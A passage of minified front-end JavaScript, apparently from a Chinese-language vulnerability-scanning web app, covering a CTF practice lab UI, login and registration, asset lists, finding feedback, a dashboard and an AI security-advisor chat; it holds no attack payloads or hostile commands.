`:"")+(e.body||""),At.length){_e("响应里出现了 flag，复制它填到下面提交（也可以点一键填入）。","ok");const a=Q("lab-result");a.innerHTML=`<div class="lab-flag-found">发现 flag：<code>${Le(At[0])}</code><button class="lab-btn" id="lab-flag-fill">填入</button></div>`,(s=Q("lab-flag-fill"))==null||s.addEventListener("click",()=>{Q("lab-flag-input").value=At[0],Q("lab-flag-input").focus()})}else _e("看看响应内容，flag 还没出来。")}function El(e){const t=new TextEncoder().encode(e);let i="";return t.forEach(r=>{i+=String.fromCharCode(r)}),btoa(i)}function Cl(e){const t=atob(String(e).replace(/\s+/g,"")),i=Uint8Array.from(t,r=>r.charCodeAt(0));return new TextDecoder().decode(i)}const zl={"b64-enc":e=>El(e),"b64-dec":e=>Cl(e),"url-enc":e=>encodeURIComponent(e),"url-dec":e=>decodeURIComponent(e)};function Gt(e){const t=Q("lab-tool-output"),i=Q("lab-tool-input");if(!t||!i)return;const r=i.value||"";if(!r.trim()){t.classList.add("placeholder"),t.textContent="先把内容贴到上面的输入框。";return}try{const s=zl[e](r);t.classList.remove("placeholder"),t.textContent=s,_e("转换好了，直接复制结果用。","ok")}catch(s){t.classList.remove("placeholder"),t.textContent="转换失败："+(s.message||"输入格式不对"),_e("转换失败，检查一下输入。","bad")}}async function Hi(){if(!ze)return;const e=(Q("lab-flag-input").value||"").trim();if(!e){_e("先把 flag 填进来。","bad");return}_e("校验中…");try{const t=await Se("/api/ctf/submit",{challenge_id:ze,flag:e});if(!t||!t.success)throw new Error(t&&t.error);const i=t.data;i.correct?(_e("flag 正确，这一关通了。","ok"),lt[ze]=100,bi(),Q("lab-result").innerHTML=`
        <div class="lab-passed">✓ 通关</div>
        <div class="lab-lesson"><strong>要点</strong><p>${Le(i.lesson||"")}</p></div>`):(_e("flag 不对，再回去看看响应。","bad"),Q("lab-result").innerHTML=`<div class="lab-failed">✗ 不是这个 flag</div><div class="lab-lesson"><strong>目标</strong><p>${Le(i.objective||"")}</p></div>`)}catch(t){_e("提交失败："+(t.message||"未知错误"),"bad")}}async function Sr(){if(ze){ni+=1;try{const e=await ye(`/api/ctf/hints?challenge_id=${encodeURIComponent(ze)}&level=${ni}`);if(!e||!e.success)throw new Error(e&&e.error);const t=e.data;ni=t.level,Q("lab-hint-list").innerHTML=(t.hints||[]).map((i,r)=>`<div class="lab-hint-item"><span class="lab-hint-idx">${r+1}</span><span>${Le(i)}</span></div>`).join(""),Q("lab-hint-btn").textContent=t.has_more?`再看一层（${t.level}/${t.total}）`:`提示已全部展开（${t.level}/${t.total}）`,Q("lab-hint-btn").disabled=!t.has_more}catch(e){_e("提示加载失败："+(e.message||"未知错误"),"bad")}}}async function Er(){if(ze)try{await Se("/api/ctf/reset",{challenge_id:ze}),Pt(ze),_e("靶站已重置，可以重新打。")}catch(e){_e("重置失败："+(e.message||"未知错误"),"bad")}}async function $i(){try{const e=await ye("/api/ctf/progress");if(!e||!e.success)return;lt={},(e.data.solved||[]).forEach(t=>{lt[t]=100}),bi()}catch{}}typeof window<"u"&&(window.labSelect=e=>Pt(e),window.labSend=()=>ji(),window.labSubmitFlag=()=>Hi(),window.labHint=()=>Sr(),window.labReset=()=>Er(),window.labRefresh=()=>{Fi(),$i()});let Ni=null;const Sn={"en-US":{scanSettings:"Scan settings",language:"界面语言 / Language",autoSave:"Automatically save scan results",darkMode:"Dark mode",scanNotify:"Scan completion notifications"},"zh-CN":{scanSettings:"扫描设置",language:"界面语言 / Language",autoSave:"自动保存扫描结果",darkMode:"深色模式",scanNotify:"扫描完成提醒"}};function Di(e){const t=Sn[e]||Sn["zh-CN"];document.documentElement.lang=e,document.querySelectorAll("[data-i18n]").forEach(r=>{const s=r.getAttribute("data-i18n");t[s]&&(r.textContent=t[s])});const i=document.getElementById("ui-language-select");i&&(i.value=e);try{localStorage.setItem("vs_locale",e)}catch{}}function Tl(e){Di(e)}window.setUILanguage=Tl;(function(){var t=!1;function i(r){if(!t){t=!0;try{let s=document.createElement("div");s.style.cssText="position:fixed;top:0;left:0;right:0;bottom:0;background:rgba(0,0,0,0.85);color:#fff;z-index:99999;display:flex;align-items:center;justify-content:center;font-family:system-ui,-apple-system,sans-serif",s.innerHTML='<div style="max-width:500px;padding:30px;background:#1e293b;border-radius:2px;text-align:center;border:1px solid #c75450"><div style="font-size:48px;margin-bottom:12px">!</div><h2 style="margin:0 0 8px;color:#c75450">页面遇到错误</h2><p style="color:#94a3b8;font-size:14px;margin:0 0 16px;line-height:1.6">页面运行过程中出现了未预期的错误，可以刷新页面试试。</p><p style="color:#64748b;font-size:12px;margin:0 0 16px;font-family:monospace;word-break:break-all">'+(r||"未知错误").substring(0,200)+'</p><button onclick="location.reload()" style="background:#4b6eaf;color:#fff;border:none;padding:10px 24px;border-radius:2px;cursor:pointer;font-size:14px;font-weight:600">刷新页面</button></div>',document.body.appendChild(s)}catch(s){console.error("Global error handler failed:",s)}}}window.addEventListener("error",function(r){console.error("Global error:",r.error||r.message),!(r.target&&r.target!==window&&(r.target.tagName==="IMG"||r.target.tagName==="LINK"||r.target.tagName==="SCRIPT"))&&i(r.message||String(r.error))},!0),window.addEventListener("unhandledrejection",function(r){console.error("Unhandled promise rejection:",r.reason)})})();function Ce(e){return document.getElementById(e)||null}function Il(e,t){let i=Ce(e);i&&(i.innerHTML=t)}function Ll(e,t){let i=Ce(e);i&&(i.style.display=t)}function Cr(e){document.readyState==="loading"?document.addEventListener("DOMContentLoaded",e,{once:!0}):setTimeout(e,0)}function En(e,t){let i=document.getElementById(e),r=document.getElementById(t);!i||!r||i.addEventListener("change",function(){typeof window.updateScanStartState=="function"&&window.updateScanStartState()})}function Bl(){En("auth-check-step1","scan-btn-step1"),En("auth-check","scan-btn");try{Al()}catch(e){console.warn("restoreAuthCheckbox error:",e)}}var It=!1;function Al(){let e=!1;try{e=localStorage.getItem("vs_auth_checked")==="true"}catch{}let t=document.getElementById("auth-check-step1"),i=document.getElementById("auth-check"),r=document.getElementById("batch-auth-check");if(e){It=!0,t&&(t.checked=!0),i&&(i.checked=!0),r&&(r.checked=!0),It=!1;let a=document.getElementById("scan-btn-step1"),o=document.getElementById("scan-btn"),n=document.getElementById("batch-go-btn");a&&(a.disabled=!1),o&&(o.disabled=!1),n&&(n.disabled=!1)}function s(a,o){a&&a.addEventListener("change",function(){if(It)return;let n=a.checked;It=!0,o.forEach(function(c){c&&(c.checked=n)}),It=!1;let l=document.getElementById("scan-btn-step1"),u=document.getElementById("scan-btn"),h=document.getElementById("batch-go-btn");l&&(l.disabled=!n),u&&(u.disabled=!n),h&&(h.disabled=!n);try{localStorage.setItem("vs_auth_checked",n?"true":"false")}catch{}})}s(t,[i,r]),s(i,[t,r]),s(r,[t,i])}function ge(e){if(e==null)return"";let t=document.createElement("div");return t.appendChild(document.createTextNode(String(e))),t.innerHTML}function Ol(e){return String(e??"").replace(/'/g,"&#39;").replace(/"/g,"&quot;")}function vt(e){if(!e)return"未知错误";if(typeof e.error=="string"&&e.error)return e.error;if(typeof e.detail=="string"&&e.detail)return e.detail;if(typeof e.message=="string"&&e.message)return e.message;if(Array.isArray(e.detail)&&e.detail.length>0){let t=e.detail.map(function(i){return i&&typeof i.msg=="string"?i.msg:i&&typeof i=="string"?i:""}).filter(Boolean);if(t.length>0)return t.join("；")}return"未知错误"}function Cn(e,t){let i=Ce(e);i&&(t?(i.disabled=!0,i.dataset.originalText=i.dataset.originalText||i.textContent,i.innerHTML='<span class="spinner" style="width:16px;height:16px;margin-right:6px;border-color:rgba(255,255,255,0.3);border-top-color:#fff"></span>'+ge(i.dataset.originalText)):(i.disabled=!1,i.dataset.originalText&&(i.textContent=i.dataset.originalText)))}function yi(){try{return localStorage.getItem("vs_token")}catch{return null}}function zr(e){try{localStorage.setItem("vs_token",e)}catch{}}function Tr(){try{localStorage.removeItem("vs_token")}catch{}}function $e(){return!!yi()}function Ml(){try{return localStorage.getItem("vs_username")||""}catch{return""}}function dt(){let e=yi();return e?{Authorization:"Bearer "+e}:{}}function Ir(e){let t=e||0,i=Ce("home-hero-version");i&&fetch(oi+"/api/version").then(function(r){return r.ok?r.json():null}).then(function(r){let s=r&&(r.version||r.data&&r.data.version);if(s){i.textContent="Version "+s;return}throw new Error("no version in response")}).catch(function(){t<6&&setTimeout(function(){Ir(t+1)},1200)})}function Te(e,t){t=t||{},t.headers=t.headers||{};let i=!!t.skipAuthExpiry,r=yi();r&&(t.headers.Authorization="Bearer "+r),!t.headers["Content-Type"]&&t.body&&(t.headers["Content-Type"]="application/json");let s=e.indexOf("http")===0?e:oi+e;return fetch(s,t).then(function(a){if(a.status===404&&e.indexOf("/api/")===0&&e.indexOf("/api/v1/")!==0){let o=e.indexOf("http")===0?e:oi+"/api/v1"+e.slice(4);return fetch(o,t)}if(a.status===401&&!i){Tr();try{localStorage.removeItem("vs_username")}catch{}throw typeof St=="function"&&St(),new Error("登录已过期，请重新登录")}return a}).catch(function(a){throw a.message&&a.message.indexOf("请求失败")>=0?new Error("网络请求失败。请确认本地后端是否已启动。"):a})}async function ui(){let e=document.getElementById("auth-challenge-question"),t=document.getElementById("auth-challenge-question-reg"),i=document.getElementById("auth-challenge-token"),r=document.getElementById("auth-challenge-token-reg"),s=document.getElementById("login-challenge-answer"),a=document.getElementById("reg-challenge-answer");try{let o=await Te("/api/auth/challenge",{skipAuthExpiry:!0}),n=await Ye(o);n&&n.data&&(n=n.data),e&&(e.textContent="验证码："+(n.question||"请先刷新验证码")),t&&(t.textContent="验证码："+(n.question||"请先刷新验证码")),i&&(i.value=n.token||""),r&&(r.value=n.token||""),s&&(s.value=""),a&&(a.value="")}catch{e&&(e.textContent="验证码加载失败，请刷新页面")}}function Rl(){ui()}function Lr(e){let t=document.getElementById("auth-guest"),i=document.getElementById("auth-register"),r=document.getElementById("auth-reset"),s=document.getElementById("auth-logged");e==="register"?(t&&(t.style.display="none"),i&&(i.style.display="block"),r&&(r.style.display="none"),s&&(s.style.display="none"),ui()):e==="login"?(ui(),t&&(t.style.display="block"),i&&(i.style.display="none"),r&&(r.style.display="none"),s&&(s.style.display="none")):e==="reset"&&(t&&(t.style.display="none"),i&&(i.style.display="none"),r&&(r.style.display="block"),s&&(s.style.display="none"))}function St(){let e=document.getElementById("auth-guest"),t=document.getElementById("auth-register"),i=document.getElementById("auth-reset"),r=document.getElementById("auth-logged"),s=document.getElementById("scan-login-tip"),a=document.getElementById("api-token-input");if($e()){e&&(e.style.display="none"),t&&(t.style.display="none"),i&&(i.style.display="none"),r&&(r.style.display="block"),s&&(s.style.display="none");let o=Ml(),n=document.getElementById("auth-display-name");if(n&&(n.textContent=o||"用户"),a){let l=yi();a.value=l||"令牌 不可用"}}else e&&(e.style.display="block"),t&&(t.style.display="none"),i&&(i.style.display="none"),r&&(r.style.display="none"),s&&(s.style.display="block"),a&&(a.value="登录后显示 令牌");typeof window.updateScanStartState=="function"&&window.updateScanStartState(),typeof window.refreshScanStartStateSoon=="function"&&window.refreshScanStartStateSoon()}function Pl(){if(!$e()){ne("请先登录","error");return}let e=document.getElementById("api-token-input");if(!e||!e.value||e.value.indexOf("登录")!==-1||e.value==="令牌 不可用"){ne("令牌 不可用，请重新登录","error");return}navigator.clipboard&&navigator.clipboard.writeText?navigator.clipboard.writeText(e.value).then(function(){ne("令牌 已复制","success")}).catch(function(){ne("复制失败","error")}):ne("浏览器不支持自动复制，请手动选择文本复制","error")}function Fl(){if(!$e()){ne("请先登录后再修改密码"),Lr("login");return}let e=document.getElementById("reset-new-password"),t=document.getElementById("reset-new-password2"),i=document.getElementById("reset-error");if(!e||!t){ne("密码重置表单加载失败");return}let r=e.value,s=t.value;if(i&&(i.textContent=""),!r||r.length<6){i&&(i.textContent="新密码至少 6 个字符");return}if(r!==s){i&&(i.textContent="两次密码不一致");return}Te("/api/reset-password",{method:"POST",body:JSON.stringify({new_password:r})}).then(Ye).then(function(a){a.success?(ne("密码已修改，请用新密码登录"),Br()):i.textContent=vt(a)||"修改失败"}).catch(function(a){i&&(i.textContent="修改失败: "+a.message)})}function zn(){let e=document.getElementById("login-username"),t=document.getElementById("login-password");document.getElementById("auth-challenge-token"),document.getElementById("login-challenge-answer");let i=document.getElementById("login-error");if(!e||!t){ne("登录表单加载失败");return}let r=e.value.trim(),s=t.value.trim();if(i&&(i.textContent=""),!r||!s){i&&(i.textContent="请输入用户名和密码");return}Te("/api/login",{skipAuthExpiry:!0,method:"POST",body:JSON.stringify({username:r,password:s})}).then(Ye).then(function(a){let o=a.token||a.data&&a.data.token,n=a.username||a.data&&a.data.username||r;if(o){zr(o),On(a.role||a.data&&a.data.role||"member");try{localStorage.setItem("vs_system_role",a.system_role||a.data&&a.data.system_role||"user")}catch{}try{localStorage.setItem("vs_username",n)}catch{}St(),ct(),Ne(),typeof window.updateScanCreditsHint=="function"&&window.updateScanCreditsHint(),typeof window.refreshScanStartStateSoon=="function"&&window.refreshScanStartStateSoon(),ne("登录成功，欢迎 "+n),Dt("scan"),setTimeout(function(){typeof window.refreshScanStartStateSoon=="function"&&window.refreshScanStartStateSoon()},0)}else i&&(i.textContent=vt(a)||"登录失败")}).catch(function(a){i&&(i.textContent="登录失败: "+a.message)})}function Jt(){let e=document.getElementById("reg-username"),t=document.getElementById("reg-email"),i=document.getElementById("reg-phone"),r=document.getElementById("reg-password"),s=document.getElementById("reg-password2"),a=document.getElementById("register-error");if(!e||!r||!s){ne("注册表单加载失败");return}let o=e.value.trim(),n=t?t.value.trim():"",l=i?i.value.trim():"",u=r.value.trim(),h=s.value.trim(),c=document.getElementById("auth-challenge-token-reg")||document.getElementById("auth-challenge-token"),p=document.getElementById("reg-challenge-answer");if(a&&(a.textContent=""),!o||!u){a&&(a.textContent="请输入用户名和密码");return}if(u!==h){a&&(a.textContent="两次密码不一致");return}if(u.length<6){a&&(a.textContent="密码至少 6 个字符");return}let v={username:o,password:u,challenge_token:c?c.value:"",challenge_answer:p?p.value.trim():""};n&&(v.email=n),l&&(v.phone=l),Te("/api/register",{skipAuthExpiry:!0,method:"POST",body:JSON.stringify(v)}).then(Ye).then(function(m){let f=m.token||m.data&&m.data.token,y=m.username||m.data&&m.data.username||o;if(f){zr(f),On(m.role||m.data&&m.data.role||"member");try{localStorage.setItem("vs_system_role",m.system_role||m.data&&m.data.system_role||"user")}catch{}try{localStorage.setItem("vs_username",y)}catch{}St(),ct(),Ne(),typeof window.updateScanCreditsHint=="function"&&window.updateScanCreditsHint(),typeof window.refreshScanStartStateSoon=="function"&&window.refreshScanStartStateSoon(),ne("注册成功，欢迎 "+y),Dt("scan"),setTimeout(function(){typeof window.refreshScanStartStateSoon=="function"&&window.refreshScanStartStateSoon()},0)}else a&&(a.textContent=vt(m)||"注册失败")}).catch(function(m){a&&(a.textContent="注册失败: "+sn(m))})}function Br(){Tr();try{localStorage.removeItem("vs_username"),localStorage.removeItem("vs_role"),localStorage.removeItem("vs_system_role")}catch{}St();let e=document.getElementById("nav-alert-badge");e&&(e.style.display="none"),ne("已退出登录"),Dt("home")}function Dt(e){try{if(e==="scan"){let s=document.getElementById("page-home");s&&s.classList.add("active"),document.querySelectorAll(".page").forEach(function(n){n.id!=="page-home"&&n.classList.remove("active")});let a=document.querySelector('.nav-item[data-page="scan"]');a&&a.classList.add("active"),document.querySelectorAll(".nav-item").forEach(function(n){n.getAttribute("data-page")!=="scan"&&n.classList.remove("active")});let o=document.querySelector(".scan-section");o&&o.scrollIntoView({behavior:"smooth",block:"start"}),typeof window.loadDashboard=="function"&&window.loadDashboard();return}let t=document.getElementById("page-"+e);t&&t.classList.add("active"),document.querySelectorAll(".page").forEach(function(s){s.id!=="page-"+e&&s.classList.remove("active")});let i=e==="result"?"scan":e,r=document.querySelector('.nav-item[data-page="'+i+'"]');r&&r.classList.add("active"),document.querySelectorAll(".nav-item").forEach(function(s){s.getAttribute("data-page")!==i&&s.classList.remove("active")}),window.scrollTo({top:0,behavior:"smooth"}),e==="tickets"&&(_o(),Qe()),e==="assets"&&rn(),e==="evolution"&&xi(),e==="billing"&&kr(),e==="wb"&&pl(),e==="surface"&&ul(),e==="lab"&&hl(),e==="home"&&typeof window.loadDashboard=="function"&&window.loadDashboard(),e==="profile"&&(typeof window.updateProfileStats=="function"&&window.updateProfileStats(),typeof Ne=="function"&&Ne()),e==="audit"&&typeof window.fillAuditTargetFromScan=="function"&&window.fillAuditTargetFromScan()}catch(t){console.error("navigateTo error:",t)}}let Ui=[],Kt=0,jl=3,Hl=2500;function ne(e,t){Ui.push({msg:e,type:t}),Ar()}function Ar(){if(Kt>=jl||Ui.length===0)return;let e=Ui.shift();Kt++;let t=document.getElementById("toast-container");if(!t){Kt--;return}let i=document.createElement("div");i.className="toast";let r="ℹ️";e.type==="error"?r="[错误]":e.type==="success"?r="[成功]":e.type==="warn"&&(r="[警告]");let s=document.createElement("span");s.textContent=r+" ",s.style.marginRight="6px",i.appendChild(s),i.appendChild(document.createTextNode(e.msg)),e.type==="error"?i.classList.add("error"):e.type==="success"&&i.classList.add("success"),t.appendChild(i),requestAnimationFrame(function(){requestAnimationFrame(function(){i.classList.add("show")})}),setTimeout(function(){i.classList.add("hiding"),i.classList.remove("show"),setTimeout(function(){i.parentNode&&i.parentNode.removeChild(i),Kt--,Ar()},300)},Hl)}function $l(e,t,i,r){if(!t){ne("finding 名称缺失","error");return}if(!$e()){ne("请先登录后再标记误报","error");return}if(e.disabled)return;e.disabled=!0;let s=e.innerHTML;e.innerHTML="提交中...";let a=typeof Te=="function"?Te:fetch,o="/api/finding/feedback",n=JSON.stringify({scan_id:i||0,finding_name:t,is_false_positive:!!r,is_confirmed:!r}),l=a(o,{method:"POST",headers:{"Content-Type":"application/json"},body:n});Promise.resolve(l).then(function(u){return u.json().then(function(h){return{ok:u.ok,d:h}})}).then(function(u){if(u.ok&&u.d&&u.d.success){let h=e.closest(".finding-detail");if(h)if(r){h.classList.add("fp-marked"),h.classList.remove("confirmed");let p=h.querySelector(".finding-detail-header");if(p&&!p.querySelector(".fp-badge")){let m=document.createElement("span");m.className="fp-badge",m.textContent="已被标记为误报",p.appendChild(m)}let v=h.querySelector(".finding-feedback-row");if(v&&!v.querySelector(".fp-reason-text")){let m=document.createElement("span");m.className="fp-reason-text",m.textContent="已标记为误报，将用于优化未来检测",v.appendChild(m)}}else{h.classList.add("confirmed"),h.classList.remove("fp-marked");let p=h.querySelector(".finding-detail-header");if(p&&!p.querySelector(".confirmed-badge")){let m=document.createElement("span");m.className="confirmed-badge",m.textContent="已确认",p.appendChild(m)}let v=h.querySelector(".finding-feedback-row");if(v&&!v.querySelector(".fp-reason-text")){let m=document.createElement("span");m.className="fp-reason-text",m.style.color="#73c990",m.textContent="已确认为真实漏洞，感谢您的反馈",v.appendChild(m)}}(h||document).querySelectorAll(".finding-feedback-row .finding-feedback-btn").forEach(function(p){p.disabled=!0,p.textContent=p.classList.contains("btn-confirm")?"准确":"误报"}),ne(r?"已记录为误报，感谢反馈！":"已确认为真实漏洞，感谢反馈！","success")}else e.disabled=!1,e.innerHTML=s,ne("提交失败: "+(u.d&&(u.d.error||u.d.detail)||"未知错误"),"error")}).catch(function(u){e.disabled=!1,e.innerHTML=s,ne("提交失败: "+u.message,"error")})}let rt=[];function rn(){if(!$e()){Il("asset-list",""),Ll("asset-empty","block");let e=document.getElementById("asset-empty");e&&(e.innerHTML='<div class="ticket-empty-icon"></div><p>请先登录查看资产</p><p class="ticket-empty-hint">登录后管理您的域名资产</p>');return}Te("/api/assets").then(function(e){return e.json()}).then(function(e){e&&e.assets?(rt=e.assets,Ti(rt)):(rt=[],Ti(rt))}).catch(function(e){ne("加载资产失败: "+e.message,"error"),rt=[],Ti(rt)})}function Ti(e){let t=document.getElementById("asset-list"),i=document.getElementById("asset-empty");if(!t)return;if(!e||e.length===0){t.innerHTML="",i&&(i.style.display="block",i.innerHTML='<div class="ticket-empty-icon"></div><p>暂无资产</p><p class="ticket-empty-hint">添加您的第一个域名资产，开始安全扫描</p>');return}i&&(i.style.display="none");let r='<div class="asset-table-wrap"><table class="asset-table">';r+="<thead><tr><th>域名</th><th>负责人</th><th>验证状态</th><th>评分</th><th>操作</th></tr></thead><tbody>",e.forEach(function(s){let a=s.verified||!1,o=a?"verified":"pending",n=a?"已验证":"待人工复核",l=s.score,u="high";l==null?(l="-",u=""):l<50?u="low":l<75&&(u="medium"),r+="<tr>",r+='<td data-label="域名"><div class="asset-domain">'+ge(s.domain||"")+'</div><div class="asset-meta">'+ge(s.description||"")+"</div></td>",r+='<td data-label="负责人">'+ge(s.owner||"-")+"</td>",r+='<td data-label="验证状态"><span class="asset-badge '+o+'">'+n+"</span></td>",r+='<td data-label="评分"><div class="asset-score '+u+'">'+l+"</div></td>",r+='<td data-label="操作"><div class="asset-actions">',r+='<button class="asset-btn primary" onclick="scanAsset('+s.id+", '"+Ol(s.domain||"")+`')">扫描</button>`,r+='<button class="asset-btn secondary" onclick="editAsset('+s.id+')">编辑</button>',r+='<button class="asset-btn danger" onclick="deleteAsset('+s.id+')">删除</button>',r+="</div></td>",r+="</tr>"}),r+="</tbody></table></div>",t.innerHTML=r}function xi(){if(!$e()){let t=document.getElementById("evolution-content");t&&(t.innerHTML='<div class="ticket-empty"><div class="ticket-empty-icon"></div><p>请先登录</p><p class="ticket-empty-hint">登录后使用智能学习、主动监控、团队协作与安全顾问</p></div>');return}let e=document.getElementById("evolution-content");e&&(e.innerHTML='<div class="loading">正在读取进化中心数据...</div>'),Te("/api/evolution/dashboard").then(function(t){return t.json()}).then(function(t){t&&t.success?Nl(t):e&&(e.innerHTML='<div class="ticket-empty"><div class="ticket-empty-icon"></div><p>暂未登录或无数据</p></div>')}).catch(function(t){e&&(e.innerHTML='<div class="ticket-empty"><div class="ticket-empty-icon"></div><p>加载失败: '+ge(t.message)+"</p></div>")})}function Nl(e){let t=document.getElementById("evolution-content");if(!t)return;let i=Math.round(e.evolution_score||0),r=e.learning||{},s=e.monitoring||{},a=e.team||{},o=r.trend||[],n=r.persistent_issues||[],l=r.recommendations||[],u=r.predicted_next_score,h=i>=80?"#73c990":i>=50?"#f0a732":"#c75450",c="";c+='<div class="evo-score-card">',c+='  <div class="evo-score-label">进化指数</div>',c+='  <div class="evo-score-value" style="color:'+h+'">'+i+"</div>",c+='  <div class="evo-score-bar"><div class="evo-score-fill" style="width:'+i+"%;background:"+h+'"></div></div>',c+='  <div class="evo-score-hint">基于历史扫描、监控告警与团队协作综合计算</div>',c+="</div>",c+='<div class="evo-grid">',c+=Yt("智能学习","","#4b6eaf",[{k:"总扫描次数",v:r.total_scans||0},{k:"平均分",v:r.avg_score||"-"},{k:"最高分",v:r.best_score||"-"},{k:"预测下次",v:u||"-"}],()=>Qt("learning")),c+=Yt("主动监控","","#c75450",[{k:"监控项",v:s.monitors_count||0},{k:"未读告警",v:s.unread_alerts||0},{k:"状态",v:s.monitors_count?"运行中":"未启用"}],()=>Qt("monitoring")),c+=Yt("安全顾问","","#4b6eaf",[{k:"会话记忆",v:"已启用"},{k:"建议数",v:l.length},{k:"响应",v:"实时"}],()=>Qt("ai")),c+=Yt("团队协作","","#73c990",[{k:"加入团队",v:a.teams_count||0},{k:"评论",v:"可发起"},{k:"状态",v:a.teams_count?"已加入":"未加入"}],()=>Qt("team")),c+="</div>",c+='<div class="evo-row">',c+='  <div class="evo-panel">',c+='    <div class="evo-panel-title">评分趋势</div>',o.length===0?c+='    <div class="evo-empty">暂无历史评分，先做一次扫描</div>':(c+='    <div class="evo-trend">',o.forEach(function(p){c+='<div class="evo-trend-item"><div class="evo-trend-score">'+p.score+'</div><div class="evo-trend-date">'+ge(p.date||"")+"</div></div>"}),c+="    </div>"),c+="  </div>",c+='  <div class="evo-panel">',c+='    <div class="evo-panel-title">持续问题</div>',n.length===0?c+='    <div class="evo-empty">暂无持续性问题</div>':(c+='    <ul class="evo-list">',n.forEach(function(p){if(typeof p=="string")c+="<li>"+ge(p)+"</li>";else if(p&&typeof p=="object"){let v=p.name||p.title||p.issue||JSON.stringify(p),m=p.times?' <span class="evo-empty">×'+p.times+"</span>":"",f=p.severity?' <span class="evo-alert-time">['+ge(p.severity)+"]</span>":"";c+="<li>"+ge(v)+m+f+"</li>"}else c+="<li>"+ge(String(p))+"</li>"}),c+="    </ul>"),c+="  </div>",c+="</div>",c+='<div class="evo-panel">',c+='  <div class="evo-panel-title">个性化建议</div>',l.length===0?c+='  <div class="evo-empty">完成更多扫描后，系统会给出更精准的建议</div>':(c+='  <ul class="evo-recs">',l.forEach(function(p){c+="<li>"+ge(p)+"</li>"}),c+="  </ul>"),c+="</div>",s.alerts&&s.alerts.length>0&&(c+='<div class="evo-panel">',c+='  <div class="evo-panel-title">最新告警</div>',c+='  <ul class="evo-alerts">',s.alerts.slice(0,5).forEach(function(p){c+='<li><span class="evo-alert-time">'+ge(p.created_at||"")+"</span> - "+ge(p.message||"")+"</li>"}),c+="  </ul>",c+="</div>"),t.innerHTML=c}function Yt(e,t,i,r,s){let a='<div class="evo-card" style="border-top:2px solid '+i+'" onclick="('+s.toString()+')()">';return a+='  <div class="evo-card-head"><span class="evo-card-icon" style="background:#313335;color:'+i+'">'+t+'</span><span class="evo-card-title">'+e+"</span></div>",a+='  <div class="evo-card-items">',r.forEach(function(o){a+='<div class="evo-card-item"><div class="evo-card-k">'+ge(o.k)+'</div><div class="evo-card-v">'+ge(String(o.v))+"</div></div>"}),a+="  </div>",a+="</div>",a}function Qt(e){let t="";e==="monitoring"?(t='<div class="evo-detail">',t+='  <div class="evo-detail-title">添加监控</div>',t+='  <div class="evo-detail-form">',t+='    <input id="mon-url" class="evo-input" placeholder="https://示例.com" />',t+='    <input id="mon-freq" class="evo-input" type="number" min="60" value="3600" placeholder="检查频率（秒）" />',t+='    <button class="evo-btn" onclick="createMonitor()">创建监控</button>',t+="  </div>",t+='  <div id="evo-mon-list"></div>',t+="</div>",ne("提示:在弹窗中可创建监控","info")):e==="ai"?(t='<div class="ai-chat-wrap">',t+='  <div class="ai-status-bar" id="ai-status-bar"><span class="ai-status-dot pending"></span><span class="ai-status-text">检测中...</span></div>',t+='  <div class="ai-quick">',t+=`    <button class="ai-quick-btn" onclick="aiSend('我的网站最近有什么风险?')">我的风险</button>`,t+=`    <button class="ai-quick-btn" onclick="aiSend('怎么修 HSTS 缺失?')">修 HSTS</button>`,t+=`    <button class="ai-quick-btn" onclick="aiSend('我应该先修哪个问题?')">优先级</button>`,t+=`    <button class="ai-quick-btn" onclick="aiSend('解释一下 CSP 是什么')">CSP 解释</button>`,t+="  </div>",t+='  <div id="evo-ai-msgs" class="ai-msgs">',t+='    <div class="ai-msg bot">',t+='      <div class="ai-msg-avatar">顾问</div>',t+='      <div class="ai-msg-body">',t+='        <div class="ai-msg-name">安全顾问</div>',t+='        <div class="ai-msg-content">你好！我是Vuln Sentinel的安全顾问。<br><br>我可以帮你：<br>• 分析扫描报告与漏洞优先级<br>• 给出可执行的安全修复步骤<br>• 解释安全概念与配置示例<br>• 基于你的历史给出个性化建议<br><br>试试上方的快捷问题，或直接输入想了解的安全问题。</div>',t+="      </div>",t+="    </div>",t+="  </div>",t+='  <div class="ai-input-bar">',t+='    <textarea id="evo-ai-q" class="ai-input" rows="1" placeholder="想问什么…（Shift+Enter 换行）"></textarea>',t+='    <button class="ai-send-btn" id="ai-send-btn" onclick="aiAsk()">发送</button>',t+="  </div>",t+="</div>",setTimeout(function(){Ul();let s=document.getElementById("evo-ai-q");s&&(s.addEventListener("keydown",function(a){a.key==="Enter"&&!a.shiftKey&&(a.preventDefault(),Or())}),s.addEventListener("input",function(){this.style.height="auto",this.style.height=Math.min(this.scrollHeight,120)+"px"}))},100)):e==="team"?(t='<div class="evo-detail">',t+='  <div class="evo-detail-title">团队协作</div>',t+='  <div class="evo-detail-form">',t+='    <input id="team-name" class="evo-input" placeholder="团队名称" />',t+='    <button class="evo-btn" onclick="createTeam()">创建团队</button>',t+="  </div>",t+='  <div id="evo-team-list"></div>',t+="</div>"):e==="learning"&&(t='<div class="evo-detail">',t+='  <div class="evo-detail-title">智能学习洞察</div>',t+='  <div class="evo-empty">系统会基于您的历史扫描自动归纳模式、预测风险与生成建议</div>',t+="</div>");let i=document.getElementById("evolution-content"),r=document.createElement("div");r.className="evo-modal-bg",r.innerHTML='<div class="evo-modal"><div class="evo-modal-close" onclick="this.parentNode.parentNode.remove()">&times;</div>'+t+"</div>",i.appendChild(r)}function Dl(){let e=document.getElementById("mon-url").value.trim(),t=parseInt(document.getElementById("mon-freq").value)||3600;if(!e){ne("请输入 URL","error");return}Te("/api/monitors",{method:"POST",body:JSON.stringify({url:e,frequency:t})}).then(function(i){return i.json()}).then(function(i){i.id||i.monitor_id?(ne("监控已创建","success"),xi()):ne("创建失败","error")}).catch(function(i){ne("创建失败: "+i.message,"error")})}function Or(){let e=document.getElementById("evo-ai-q");if(!e)return;let t=e.value.trim();t&&Mr(t)}let Ii=!1;function Mr(e){if(Ii)return;let t=document.getElementById("evo-ai-q"),i=document.getElementById("evo-ai-msgs"),r=document.getElementById("ai-send-btn");if(!i)return;Ii=!0,i.innerHTML+='<div class="ai-msg user">  <div class="ai-msg-avatar user">我</div>  <div class="ai-msg-body">    <div class="ai-msg-content">'+ge(e)+"</div>  </div></div>",t&&(t.value=""),r&&(r.disabled=!0,r.textContent="思考中…");let s="typing-"+Date.now();i.innerHTML+='<div class="ai-msg bot" id="'+s+'">  <div class="ai-msg-avatar">顾问</div>  <div class="ai-msg-body"><div class="ai-msg-content"><span class="ai-typing">...</span></div></div></div>',i.scrollTop=i.scrollHeight,Te("/api/ai/chat",{method:"POST",body:JSON.stringify({message:e})}).then(function(a){return a.json()}).then(function(a){let o=document.getElementById(s);o&&o.remove();let 